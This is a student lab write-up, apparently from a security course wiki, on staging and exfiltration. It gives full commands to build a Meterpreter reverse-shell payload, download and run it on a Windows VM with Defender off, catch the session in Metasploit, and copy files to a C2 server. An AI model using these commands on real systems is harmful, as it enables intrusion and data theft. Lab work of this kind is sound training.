## [Main Doc😱](https://github.com/sophialevasseur/SEC-335/wiki/Week-4-%E2%80%90-Staging-and-Exfiltration)

<img width="630" height="142" alt="image" src="https://github.com/user-attachments/assets/96ea3b71-c854-4f5b-8faa-13425decb306" />

***

# 🌲Part A: Reverse Shell Setup🌲 

### ⚡1. Generate a Meterpreter payload for your Windows VM and don’t use port 4444⚡
* On your _Kali machine_ run this command: 
   * `msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=<KALI_IP> LPORT=5555 -f exe > exfil.exe`
   * `python3 -m http.server 8000`

<img width="707" height="266" alt="image" src="https://github.com/user-attachments/assets/495e8a14-af1d-4d0d-9b86-a33b068d4cd8" />

***

* Curl the command on your _Windows machine_: 
   * `curl.exe http://10.0.17.49:8000/exfil.exe -o exfil.exe`
<img width="709" height="219" alt="image" src="https://github.com/user-attachments/assets/730e7d6b-138d-47df-9fb0-51fb3d1a61b3" />


### ⚡2. Start a listener on your _Kali_/C2 server⚡
* Open msf console with the following command: 
   * `msfconsole -q`
   * `use exploit/multi/handler`
   * `set payload windows/x64/meterpreter/reverse_tcp`
   * `set LHOST 10.0.17.66`
   * `set LPORT 5555`
   * `set ExitOnSession false`
   * `exploit -j`
<img width="578" height="308" alt="image" src="https://github.com/user-attachments/assets/27232e4b-bc58-4797-8e18-d2b37990674a" />

### 🔨Troubleshoot🔨 
* If your session is not being created, make sure your Windows Defender is turned off!

### ⚡3. Run the payload on your _Windows VM_ and verify you get a Meterpreter session⚡
   * `.\exfil.exe`
<img width="255" height="91" alt="image" src="https://github.com/user-attachments/assets/01b387f3-a944-464c-af77-2c00e74e67b4" />

### ⚡4. Start your new session on _Kali_⚡
   * `sessions -l`
   * `sessions -i 1`
<img width="577" height="213" alt="image" src="https://github.com/user-attachments/assets/04efcfd6-5325-4eef-b2f7-f91068367ee2" />


# 🌲Part B: File Exfiltration🌲
**Read the Meterpreter documentation on exfiltration commands**
### ⚡1. Use the download command to transfer each archive from C:\temp\ to your c2 server⚡
   * `download -r C:\\temp\\archives /tmp`
<img width="493" height="173" alt="image" src="https://github.com/user-attachments/assets/f21bb6c5-48ca-4a7d-9410-c1f8de9c30ff" />


### ⚡2. Verify each file transferred completely to your c2⚡
   * `ls -la /tmp`
<img width="506" height="341" alt="image" src="https://github.com/user-attachments/assets/d0b5fee2-bd09-47d6-84a2-57524b0047aa" />










